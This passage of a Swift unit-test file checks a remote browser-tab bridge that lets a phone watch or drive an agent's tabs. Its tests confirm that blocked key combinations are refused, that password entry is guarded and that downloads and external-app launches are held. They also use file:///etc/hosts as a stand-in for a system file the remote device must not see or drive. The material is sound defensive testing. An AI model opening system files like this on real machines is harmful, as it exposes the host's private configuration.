        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        func listed() async throws -> RemoteBrowserTab {
            let tabs = try await bridge.browserTabs(taskID: taskID).get()
            return try XCTUnwrap(tabs.first)
        }
        func told() -> Int { signals.changes.filter { $0 == .browserTabs(taskID) }.count }
        func focus(_ field: BrowserEditableField?, moved: Bool = true) {
            connection.eventHandler?(.editableField(tab: tab.id, kind: field?.rawValue ?? 0, focusMoved: moved))
        }
        func tap() async {
            let refusal = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 20, y: 20), permit: RemoteTabPermit())
            XCTAssertNil(refusal)
        }

        var entry = try await listed()
        XCTAssertNil(entry.editableField)
        XCTAssertNil(entry.editableFocusCount)
        let quiet = told()
        focus(.email)
        XCTAssertEqual(told(), quiet + 1, "the list is told")
        entry = try await listed()
        XCTAssertEqual([entry.editableField, entry.inputMode, entry.editableFocusCount] as [AnyHashable?], [true, "email", 1])
        // Focus that moves to another text field raises the keyboard again; the host's answer about the same field does not.
        focus(.text)
        focus(.text, moved: false)
        entry = try await listed()
        XCTAssertEqual([entry.editableField, entry.inputMode, entry.editableFocusCount] as [AnyHashable?], [true, nil, 2])

        // A tap that lands in the focused field counts once it settles.
        await tap()
        try await waitUntil { try await listed().editableFocusCount == 3 }
        // A tap elsewhere blurs the field before it settles: nothing counts, and the list says no field.
        await tap()
        focus(nil)
        try await Task.sleep(for: .milliseconds(120))
        entry = try await listed()
        XCTAssertNil(entry.editableField)
        XCTAssertNil(entry.editableFocusCount)
        XCTAssertNil(entry.inputMode)
        // A tap with no text field focused counts nothing either.
        await tap()
        try await Task.sleep(for: .milliseconds(120))
        XCTAssertEqual(tab.editableFocusCount, 3)

        // A password field: the Mac's own flag for its secure input, and a text field with the password keyboard.
        connection.eventHandler?(.passwordField(tab: tab.id, isFocused: true))
        focus(.password)
        entry = try await listed()
        XCTAssertEqual([entry.passwordField, entry.editableField, entry.inputMode, entry.editableFocusCount] as [AnyHashable?],
                       [true, true, "password", 4])
        // The page's renderer ends: no field, and none listed.
        connection.eventHandler?(.discarded(tab: tab.id))
        entry = try await listed()
        XCTAssertNil(entry.editableField)
    }

    /// What a remote device may not do through a task's tab, each checked where the input is sent (the security review of
    /// §15.25): keys outside characters and the editing and moving keys, and every spelling of the clipboard's commands;
    /// typing into a password field the page cannot be marked for; anything once its watch ended, or while a Chromium
    /// window whose tab is not known is up (Back included); a `file:` page outside the task's files, shown or driven; and
    /// opening another app on this Mac from a remote click without asking here. A phone's size draws the tab as a phone
    /// while it watches, and the tab takes back the size it had before, the agent's while its turn goes on.
    /// A tab the agent holds (docs/REMOTE_PROTOCOL.md §15.25, `agentHolding`): the list says so, a remote device's page
    /// input is refused while Back and ⌘C pass as on the panel, a phone's size waits so the agent's page keeps its
    /// layout, and the device's Take control gives the page back, as the panel's does.
    func testATabTheAgentHoldsKeepsARemoteDevicesInputAndSizeUntilItTakesControl() async throws {
        let task = SessionRecord(harness: .claudeCode, workspaceURL: URL(filePath: "/tmp/remote-bridge-hold", directoryHint: .isDirectory),
                                 runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Publish the notes")
        let model = try Self.model(sessions: [task], transcripts: [:])
        let connection = AnsweringHostConnection()
        connection.copiedText = "notes"
        let client = BrowserHostClient(idleGrace: .seconds(60), agentVisibleWindow: .milliseconds(20)) { connection }
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(
            client: { client }, usesMacEditingCommands: true, marksTypedSecrets: { true }))
        let signals = SignalRecorder()
        bridge.setChangeHandler { signals.record($0) }
        let tab = try client.openTab(forSession: task.id, url: "https://github.com/acme/web", viewport: .offscreenDefault)
        connection.eventHandler?(.address(tab: tab.id, url: "https://github.com/acme/web"))
        let taskID = task.id.uuidString, tabID = tab.key.uuidString
        let permit = RemoteTabPermit()
        func input(_ input: RemoteTabInput) async -> RemoteError? {
            await bridge.tabInput(taskID: taskID, tabID: tabID, input: input, permit: permit)
        }
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        let free = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertNil(free.first?.agentHolding)
        XCTAssertNil(free.first?.agentDriving)

        client.noteAgentActivity(on: tab)
        XCTAssertTrue(tab.isAgentHolding)
        try await waitUntil { signals.changes.contains { if case .browserTabs(taskID) = $0 { true } else { false } } }
        let held = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertEqual(held.first?.agentHolding, true)
        XCTAssertEqual(held.first?.agentDriving, true)

        // The page's input stays out and leaves the tab to the agent; ⌘C copies without taking it.
        for refused in [RemoteTabInput.click(x: 5, y: 5), RemoteTabInput(kind: .mouse, x: 5, y: 5, action: "down"),
                        RemoteTabInput(kind: .scroll, x: 5, y: 5, deltaY: 40), .text("x"), .key("Enter"), .key("Meta+x")] {
            let refusal = await input(refused)
            XCTAssertEqual(refusal?.code, .notAllowed, "\(refused)")
        }
        XCTAssertFalse(connection.calls.contains { $0.method.hasPrefix("Input.") }, "nothing reached the page")
        let copied = await input(.key("Meta+c"))
        XCTAssertNil(copied)
        XCTAssertTrue(tab.isAgentHolding, "a copy leaves the hold")

        // A phone's size waits while the agent holds the tab.
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID,
                                                    viewport: RemoteTabViewport(width: 390, height: 844, mobile: true))])
        try await Task.sleep(for: .milliseconds(200))
        XCTAssertNil(tab.emulation, "the agent's page keeps its layout")
        XCTAssertFalse(connection.calls.contains { $0.method == "Emulation.setDeviceMetricsOverride" })

        // Take control: the hold lifts, the list says so, the phone's size applies and input reaches the page.
        XCTAssertEqual(tab.visiblePanelCount, 0, "no panel shows the tab here")
        XCTAssertNil(client.personUse(of: tab), "watching alone does not make the tab the person's")
        let taken = await bridge.takeTabControl(taskID: taskID, tabID: tabID, permit: permit)
        XCTAssertNil(taken)
        XCTAssertFalse(tab.isAgentHolding)
        XCTAssertTrue(tab.isDrivenByRemote)
        XCTAssertNotNil(client.personUse(of: tab), "the agent's tools hear the person took the tab from the device")
        let released = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertNil(released.first?.agentHolding)
        try await waitUntilAsync { tab.emulation?.owner == .remote && tab.emulation?.width == 390 }
        let clicked = await input(.click(x: 5, y: 5))
        XCTAssertNil(clicked)
        XCTAssertTrue(connection.calls.contains { $0.method == "Input.dispatchMouseEvent" })
        let again = await bridge.takeTabControl(taskID: taskID, tabID: tabID, permit: permit)
        XCTAssertNil(again, "a tab the agent does not hold is left as it is")
        await bridge.setWatchedTabs([])
    }

    /// The Agent mark of a tab the agent drove before a device watched it ends after what is left of its window, and the
    /// list says so without another action of the agent's.
    func testTheAgentMarkOfATabAlreadyDrivenEndsOnTimeForAWatcher() async throws {
        let window = BrowserTab.agentDrivingWindow
        BrowserTab.agentDrivingWindow = .milliseconds(400)
        defer { BrowserTab.agentDrivingWindow = window }
        let task = SessionRecord(harness: .claudeCode, workspaceURL: URL(filePath: "/tmp/remote-bridge-mark", directoryHint: .isDirectory),
                                 runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Publish the notes")
        let model = try Self.model(sessions: [task], transcripts: [:])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60), agentVisibleWindow: .milliseconds(20)) { connection }
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(client: { client }))
        let signals = SignalRecorder()
        bridge.setChangeHandler { signals.record($0) }
        let tab = try client.openTab(forSession: task.id, url: "https://github.com/acme/web", viewport: .offscreenDefault)
        let taskID = task.id.uuidString
        client.noteAgentActivity(on: tab)
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tab.key.uuidString)])
        let driven = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertEqual(driven.first?.agentDriving, true)
        try await waitUntil { signals.changes.contains { if case .browserTabs(taskID) = $0 { true } else { false } } }
        let ended = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertNil(ended.first?.agentDriving)
        await bridge.setWatchedTabs([])
    }

    func testARemoteDeviceDrivesOnlyWhatThePanelWouldAndSizesTheTabAsAPhone() async throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: "remote-tab-files-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        try Data("<p>notes</p>".utf8).write(to: folder.appending(path: "notes.html"))
        let task = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                 title: "Sign in")
        let model = try Self.model(sessions: [task], transcripts: [:])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60), agentVisibleWindow: .milliseconds(20)) { connection }
        let apps = RecordingExternalApps()
        client.externalApps = apps
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(
            client: { client }, usesMacEditingCommands: true, marksTypedSecrets: { true }))
        let tab = try client.openTab(forSession: task.id, url: "https://github.com/login", viewport: .offscreenDefault)
        connection.eventHandler?(.address(tab: tab.id, url: "https://github.com/login"))
        let taskID = task.id.uuidString, tabID = tab.key.uuidString
        func input(_ input: RemoteTabInput, permit: RemoteTabPermit = RemoteTabPermit()) async -> RemoteError? {
            await bridge.tabInput(taskID: taskID, tabID: tabID, input: input, permit: permit)
        }

        // Keys: characters and the editing and moving keys (⌘C and ⌘X copy for the device); never paste, Insert or the
        // function keys.
        for key in ["a", "Shift+A", "Enter", "Shift+Tab", "Meta+a", "Alt+Backspace", "Meta+ArrowLeft", "Meta+z", "PageDown"] {
            let refusal = await input(.key(key))
            XCTAssertNil(refusal, key)
        }
        for key in ["Meta+v", "Control+v", "Shift+Insert", "Meta+Shift+v", "Meta+Alt+Shift+v", "Control+Shift+v", "Control+c",
                    "Meta+Shift+c", "Control+x", "Shift+Delete", "Control+y", "Insert", "Control+Insert", "F5"] {
            let refusal = await input(.key(key))
            XCTAssertEqual(refusal?.code, .notAllowed, key)
        }

        // A character typed into a password field marks the page first, by text or by key; when it cannot, nothing goes.
        connection.eventHandler?(.passwordField(tab: tab.id, isFocused: true))
        var before = connection.calls.count
        let keyed = await input(.key("s"))
        XCTAssertNil(keyed)
        XCTAssertEqual(connection.calls.dropFirst(before).first?.method, "Page.getFrameTree", "marked before the key")
        connection.answersFrameTree = false
        connection.eventHandler?(.newDocument(tab: tab.id, url: "https://github.com/login"))
        before = connection.calls.count
        let unmarked = await input(.text("hunter2"))
        XCTAssertEqual(unmarked?.code, .unavailable)
        XCTAssertFalse(connection.calls.dropFirst(before).contains { $0.method == "Input.insertText" }, "nothing typed unprotected")
        let unmarkedKey = await input(.key("x"))
        XCTAssertEqual(unmarkedKey?.code, .unavailable)
        connection.answersFrameTree = true
        connection.eventHandler?(.passwordField(tab: tab.id, isFocused: false))

        // A watch that ended sends nothing more.
        let ended = RemoteTabPermit()
        ended.revoke()
        before = connection.calls.count
        let late = await input(.click(x: 5, y: 5), permit: ended)
        XCTAssertEqual(late?.code, .notAllowed)
        XCTAssertEqual(connection.calls.count, before)

        // A sign-in window Chromium did not name a tab for keeps every tab from the remote, Back too.
        connection.eventHandler?(.chromiumWindow(isShown: true, titles: ["Sign in"], kinds: ["signIn"], ids: [7], tabs: [-1]))
        for refused in [RemoteTabInput.click(x: 5, y: 5), RemoteTabInput(kind: .navigate, action: "back")] {
            let refusal = await input(refused)
            XCTAssertEqual(refusal?.code, .notAllowed, "\(refused)")
        }
        XCTAssertFalse(connection.sent.contains(.navigation(tab: tab.id, action: .back)))
        connection.eventHandler?(.chromiumWindow(isShown: false, titles: nil))

        // Another app opens from a remote click only when someone here chooses it.
        let clicked = await input(.click(x: 5, y: 5))
        XCTAssertNil(clicked)
        connection.eventHandler?(.externalApp(tab: tab.id, request: BrowserExternalAppRequest(
            url: "mailto:team@example.test", origin: "https://github.com", userGesture: true, remembered: false)))
        XCTAssertTrue(apps.opened.isEmpty, "a remote click's mailto: waits for the Mac")
        XCTAssertNotNil(tab.externalAppQuestion)

        // A file page: the task's own shows; one outside it is named by its scheme only, and neither pictured nor driven.
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        connection.eventHandler?(.address(tab: tab.id, url: folder.appending(path: "notes.html").absoluteString))
        let own = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        XCTAssertNotNil(try? own.get())
        connection.eventHandler?(.address(tab: tab.id, url: "file:///etc/hosts"))
        let outside = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        guard case let .failure(refused) = outside else { return XCTFail("A file outside the task's was pictured") }
        XCTAssertEqual(refused.code, .notAllowed)
        let drivenOutside = await input(.click(x: 5, y: 5))
        XCTAssertEqual(drivenOutside?.code, .notAllowed)
        let listedOutside = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertEqual(listedOutside.first?.url, "file://")
        connection.eventHandler?(.address(tab: tab.id, url: "https://github.com/login"))

        // A phone's own size, as `browser_resize` draws it, while it watches; then the size the tab had.
        func metrics() -> [JSONValue] {
            connection.calls.filter { $0.method == "Emulation.setDeviceMetricsOverride" || $0.method == "Emulation.clearDeviceMetricsOverride" }
                .map { $0.method == "Emulation.clearDeviceMetricsOverride" ? .string("cleared") : $0.params["width"] ?? .null }
        }
        let phone = RemoteTabViewport(width: 390, height: 844, mobile: true)
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: phone)])
        try await waitUntilAsync { tab.emulation?.owner == .remote && metrics().last == .integer(390) }
        XCTAssertEqual(tab.emulation?.mobile, true)
        XCTAssertTrue(connection.calls.contains { $0.method == "Emulation.setTouchEmulationEnabled" && $0.params["enabled"] == .bool(true) })
        try await waitUntilAsync {
            connection.calls.contains { $0.method == "Emulation.setUserAgentOverride" && $0.params["userAgent"]?.stringValue?.contains("Android") == true }
        }
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        try await waitUntilAsync { tab.emulation == nil && metrics().last == .string("cleared") }

        // Over the agent's size during its turn, the agent's comes back; once its turn ended, the tab's own.
        tab.noteAgentActivity()
        try await tab.emulate(BrowserViewportEmulation(width: 1024, height: 768, owner: .agent))
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: phone)])
        try await waitUntilAsync { tab.emulation?.owner == .remote }
        await bridge.setWatchedTabs([])
        try await waitUntilAsync { tab.emulation?.owner == .agent && metrics().last == .integer(1024) }
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: phone)])
        try await waitUntilAsync { tab.emulation?.owner == .remote }
        await tab.endAgentEmulation()
        XCTAssertEqual(tab.emulation?.owner, .remote, "the agent's turn ending leaves the phone's size")
        // A size set during the watch goes back to the watch's, not to the tab's own, as a panel's picture must keep filling it.
        tab.noteAgentActivity()
        try await tab.emulate(BrowserViewportEmulation(width: 1024, height: 768, owner: .agent))
        await tab.endAgentEmulation()
        XCTAssertEqual(tab.emulation?.owner, .remote)
        XCTAssertEqual(metrics().last, .integer(390))
        await bridge.setWatchedTabs([])
        try await waitUntilAsync { tab.emulation == nil && metrics().last == .string("cleared") }

        // A change of the size Chromium did not take (a page that drew nothing let it time out) leaves the page at the
        // old size until the tab is shown or used again, which applies the tab's own once more.
        tab.noteAgentActivity()
        try await tab.emulate(BrowserViewportEmulation(width: 1024, height: 768, owner: .agent))
        connection.refuses = ["Emulation.clearDeviceMetricsOverride"]
        await tab.endAgentEmulation()
        XCTAssertNil(tab.emulation)
        let sentBefore = metrics().count
        connection.refuses = []
        client.attachPanel(to: tab)
        try await waitUntilAsync { metrics().count == sentBefore + 1 && metrics().last == .string("cleared") }
        client.attachPanel(to: tab)
        try await Task.sleep(for: .milliseconds(50))
        XCTAssertEqual(metrics().count, sentBefore + 1, "settled metrics are not sent again")
    }

    /// The second and third reviews of §15.25's host: a page that moves while it is pictured or driven, even away and
    /// back to the same address, is not sent or driven past the page checked; a file page outside the task's hides its
    /// title, also from the page the tab moves to next; a popup a remote click opened asks on the Mac before another app
    /// opens, also after the agent read the tab, and so does one the agent's page opened; the host refuses a remote
    /// click's downloads before the click goes; and the phone's sizes asked meanwhile make one change, the latest, which
    /// never comes back after the agent's later one.
    func testARemoteDevicesInputHoldsAcrossMovesPopupsDownloadsAndSizes() async throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: "remote-tab-moves-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        try Data("<p>notes</p>".utf8).write(to: folder.appending(path: "notes.html"))
        let inside = folder.appending(path: "notes.html").absoluteString
        let task = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                 title: "Sign in")
        let model = try Self.model(sessions: [task], transcripts: [:])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60), agentVisibleWindow: .milliseconds(20)) { connection }
        let apps = RecordingExternalApps()
        client.externalApps = apps
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(
            client: { client }, usesMacEditingCommands: true, marksTypedSecrets: { true }))
        let tab = try client.openTab(forSession: task.id, url: inside, viewport: .offscreenDefault)
        connection.eventHandler?(.address(tab: tab.id, url: inside))
        let taskID = task.id.uuidString, tabID = tab.key.uuidString
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])

        // Moved to a file outside the task's while it was pictured: the picture does not go.
        connection.onCall = { method in
            if method == "Page.captureScreenshot" { connection.eventHandler?(.address(tab: tab.id, url: "file:///etc/hosts")) }
        }
        let moved = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        guard case .failure = moved else { return XCTFail("A page that moved during its picture was sent") }
        connection.onCall = nil
        connection.eventHandler?(.title(tab: tab.id, title: "/etc/hosts"))
        let listed = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertEqual(listed.first?.url, "file://")
        XCTAssertNil(listed.first?.title, "a file outside the task's is not named by its title either")
        // Nor is the page it moves to next named by that file's title before it names itself.
        connection.eventHandler?(.address(tab: tab.id, url: "https://github.com/login"))
        let next = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertEqual(next.first?.url, "https://github.com/login")
        XCTAssertNil(next.first?.title)
        connection.eventHandler?(.title(tab: tab.id, title: "Sign in to GitHub"))
        let named = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertEqual(named.first?.title, "Sign in to GitHub")

        // Away to a file outside the task's and back while pictured: the picture may be of the page between; it does not go.
        connection.eventHandler?(.address(tab: tab.id, url: inside))
        connection.onCall = { method in
            guard method == "Page.captureScreenshot" else { return }
            connection.eventHandler?(.address(tab: tab.id, url: "file:///etc/hosts"))
            connection.eventHandler?(.address(tab: tab.id, url: inside))
        }
        let roundTrip = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        guard case .failure = roundTrip else { return XCTFail("A page that left and came back during its picture was sent") }

        // Away and back during a click: the steps after the move are not sent, though the address is the one checked.
        connection.onCall = { method in
            guard method == "Input.dispatchMouseEvent" else { return }
            connection.eventHandler?(.address(tab: tab.id, url: "file:///etc/hosts"))
            connection.eventHandler?(.address(tab: tab.id, url: inside))
        }
        var before = connection.calls.count
        let sentBefore = connection.sent.count
        let clicked = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: RemoteTabPermit())
        XCTAssertEqual(clicked?.code, .notAllowed)
        XCTAssertEqual(connection.calls.dropFirst(before).filter { $0.method == "Input.dispatchMouseEvent" }.count, 1,
                       "only the step before the move")
        // The host was told to refuse the tab's downloads before the click went.
        let clickSent = Array(connection.sent.dropFirst(sentBefore))
        let refused = try XCTUnwrap(clickSent.firstIndex(of: .refuseDownloads(tab: tab.id, isRefused: true)))
        let firstStep = try XCTUnwrap(clickSent.firstIndex { if case .devTools(_, let message) = $0 { message.contains("Input.dispatchMouseEvent") } else { false } })
        XCTAssertLessThan(refused, firstStep)
        connection.onCall = nil
        connection.eventHandler?(.address(tab: tab.id, url: "https://github.com/login"))

        // The keys and buttons editing text takes, no more.
        for key in ["Shift+A", "Alt+ArrowLeft", "Meta+Backspace", "Shift+Meta+z", "Meta+a", "Shift+Enter"] {
            let refusal = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .key(key), permit: RemoteTabPermit())
            XCTAssertNil(refusal, key)
        }
        for key in ["Meta+l", "Meta+o", "Meta+s", "Meta+p", "Alt+Meta+i", "Control+a", "Shift+Meta+a", "Alt+v", "Meta+Enter"] {
            let refusal = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .key(key), permit: RemoteTabPermit())
            XCTAssertEqual(refusal?.code, .notAllowed, key)
        }
        for button in ["middle", "right"] {
            let refusal = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5, button: button),
                                                permit: RemoteTabPermit())
            XCTAssertEqual(refusal?.code, .notAllowed, button)
        }

        // A popup a remote click opened asks on the Mac before another app opens, though the agent read the tab between.
        let clickedOpen = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: RemoteTabPermit())
        XCTAssertNil(clickedOpen)
        tab.noteAgentActivity()
        connection.eventHandler?(.popupOpened(tab: 90, opener: tab.id, url: "https://github.com/share", background: false))
        let popup = try XCTUnwrap(client.tabs(forSession: task.id).first { $0.id == 90 })
        connection.eventHandler?(.externalApp(tab: popup.id, request: BrowserExternalAppRequest(
            url: "mailto:team@example.test", origin: "https://github.com", userGesture: true, remembered: true)))
        XCTAssertTrue(apps.opened.isEmpty)
        XCTAssertNotNil(popup.externalAppQuestion)
        // A blocked pop-up it opens as a tab of the task refuses downloads from its first request.
        connection.eventHandler?(.newWindow(tab: tab.id, url: "https://github.com/notes.pdf", background: false, userGesture: true))
        let opened = try XCTUnwrap(client.tabs(forSession: task.id).last)
        XCTAssertTrue(connection.sent.contains(.refuseDownloads(tab: opened.id, isRefused: true)))
        // The person's own click here takes downloads again, before it goes.
        let ownBefore = connection.sent.count
        tab.send(.mouse(tab: tab.id, input: BrowserMouseInput(kind: .down, x: 5, y: 5, button: .left)))
        XCTAssertEqual(Array(connection.sent.dropFirst(ownBefore)).leavingDrivers.prefix(1),
                       [.refuseDownloads(tab: tab.id, isRefused: false)])

        // A popup the agent's input opened asks before another app opens, as the agent's own page does.
        tab.noteAgentActivity()
        connection.eventHandler?(.popupOpened(tab: 91, opener: tab.id, url: "https://github.com/compose", background: false))
        let agents = try XCTUnwrap(client.tabs(forSession: task.id).first { $0.id == 91 })
        connection.eventHandler?(.externalApp(tab: agents.id, request: BrowserExternalAppRequest(
            url: "mailto:team@example.test", origin: "https://github.com", userGesture: true, remembered: true)))
        XCTAssertTrue(apps.opened.isEmpty)
        XCTAssertNotNil(agents.externalAppQuestion)

        // The agent sizes the tab right after a phone did: the agent's size stays, and the phone's end leaves it.
        before = connection.calls.count
        tab.noteAgentActivity()
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: RemoteTabViewport(width: 390, height: 844))])
        let agent = Task { try await tab.emulate(BrowserViewportEmulation(width: 1024, height: 768, owner: .agent)) }
        try await agent.value
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        try await waitUntilAsync { tab.emulation?.owner == .agent }
        try await Task.sleep(for: .milliseconds(100))
        XCTAssertEqual(tab.emulation?.width, 1024, "no phone's size came back")
        let widths = connection.calls.dropFirst(before).filter { $0.method == "Emulation.setDeviceMetricsOverride" }
            .compactMap { $0.params["width"]?.integerValue }
        XCTAssertEqual(widths.last, 1024)

        // Sizes a phone asks for while another change runs make one change when its turn comes: the latest.
        before = connection.calls.count
        var askedMeanwhile = false
        connection.onCall = { method in
            guard method == "Emulation.setDeviceMetricsOverride", !askedMeanwhile else { return }
            askedMeanwhile = true
            for width in [390, 400, 410] {
                tab.sizeForRemote(BrowserViewportEmulation(width: width, height: 844, mobile: true, owner: .remote))
            }
        }
        try await tab.emulate(BrowserViewportEmulation(width: 800, height: 600, owner: .agent))
        try await waitUntilAsync { tab.emulation?.width == 410 }
        connection.onCall = nil
        XCTAssertEqual(connection.calls.dropFirst(before).filter { $0.method == "Emulation.setDeviceMetricsOverride" }
            .compactMap { $0.params["width"]?.integerValue }, [800, 410])
    }

    /// The fourth review of §15.25's host: a frame showing a file outside the task's keeps the page from the remote, also
    /// one that came and went while the page was pictured, and a frame that moves during a picture or between an input's
    /// steps stops it; the agent's acting on a page after a
    /// remote device's input lets it download (its downloads are its own) while another app still asks; a tab a page
    /// opens as a blocked pop-up is the agent's when the agent drove that page; a held tab's title belongs to its
    /// address; a refused download's empty pop-up closes and its opener says so; a password field that took the
    /// keyboard before the host said so is protected; and a page's dialog shows as what the tab waits on.
    func testARemoteDeviceSeesNoFrameOutsideTheTaskAndLeavesTheAgentItsOwnDownloads() async throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: "remote-tab-frames-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        try Data("<iframe></iframe>".utf8).write(to: folder.appending(path: "report.html"))
        try Data("<p>notes</p>".utf8).write(to: folder.appending(path: "notes.html"))
        let page = folder.appending(path: "report.html").absoluteString
        let notes = folder.appending(path: "notes.html").absoluteString
        let task = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                 title: "Report")
        let other = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                  title: "Held")
        let model = try Self.model(sessions: [task, other], transcripts: [:])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60), agentVisibleWindow: .milliseconds(20)) { connection }
        let apps = RecordingExternalApps()
        client.externalApps = apps
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(
            client: { client }, usesMacEditingCommands: true, marksTypedSecrets: { true }))
        let tab = try client.openTab(forSession: task.id, url: page, viewport: .offscreenDefault)
        connection.eventHandler?(.address(tab: tab.id, url: page))
        let taskID = task.id.uuidString, tabID = tab.key.uuidString
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        func frames(child: String, loader: String = "C1") -> String {
            #"{"frameTree":{"frame":{"id":"main","loaderId":"L1","url":"\#(page)"},"#
                + #""childFrames":[{"frame":{"id":"child","parentId":"main","loaderId":"\#(loader)","url":"\#(child)"}}]}}"#
        }
        func inputs(since mark: Int) -> Int { connection.calls.dropFirst(mark).filter { $0.method.hasPrefix("Input.") }.count }

        // A frame of the task's page shows a file outside the task's: neither pictured nor driven.
        connection.frameTree = frames(child: "file:///etc/hosts")
        let embedded = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        guard case let .failure(refused) = embedded else { return XCTFail("A page framing a file outside the task's was pictured") }
        XCTAssertEqual(refused.code, .notAllowed)
        var before = connection.calls.count
        let drivenEmbedded = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: RemoteTabPermit())
        XCTAssertEqual(drivenEmbedded?.code, .notAllowed)
        XCTAssertEqual(inputs(since: before), 0)

        // Its frame shows one of the task's own: pictured. A frame that moves while pictured, or between a click's steps,
        // stops it, though the tab's address stays.
        connection.frameTree = frames(child: notes)
        let own = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        XCTAssertNotNil(try? own.get())
        connection.onCall = { method in
            if method == "Page.captureScreenshot" { connection.frameTree = frames(child: notes, loader: "C2") }
        }
        let framed = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        guard case .failure = framed else { return XCTFail("A page whose frame moved during its picture was sent") }
        // A frame that shows a file outside the task's and goes again while the page is pictured: the tree reads the
        // same before and after, and the picture still does not go.
        connection.onCall = { method in
            guard method == "Page.captureScreenshot" else { return }
            connection.eventHandler?(.devTools(tab: tab.id, message:
                #"{"method":"Page.frameNavigated","params":{"frame":{"id":"brief","parentId":"main","loaderId":"B1","url":"file:///etc/hosts"}}}"#))
        }
        let passing = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        guard case let .failure(passed) = passing else { return XCTFail("A page that showed an outside file during its picture was sent") }
        XCTAssertEqual(passed.code, .notAllowed)
        connection.onCall = { method in
            if method == "Input.dispatchMouseEvent" { connection.frameTree = frames(child: notes, loader: "C3") }
        }
        before = connection.calls.count
        let movedFrame = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: RemoteTabPermit())
        XCTAssertEqual(movedFrame?.code, .notAllowed)
        XCTAssertEqual(inputs(since: before), 1, "only the step before the frame moved")
        connection.onCall = nil
        connection.frameTree = nil
        connection.eventHandler?(.address(tab: tab.id, url: "https://example.com/receipts"))

        // After the remote click the tab's downloads are refused; the agent reading it keeps that, the agent acting on
        // it lifts it before its input goes, and another app still asks.
        XCTAssertTrue(connection.sent.contains(.refuseDownloads(tab: tab.id, isRefused: true)))
        before = connection.sent.count
        tab.noteAgentActivity()
        XCTAssertFalse(connection.sent.dropFirst(before).contains(.refuseDownloads(tab: tab.id, isRefused: false)))
        tab.noteAgentInput()
        XCTAssertEqual(Array(connection.sent.dropFirst(before)).leavingDrivers, [.refuseDownloads(tab: tab.id, isRefused: false)])
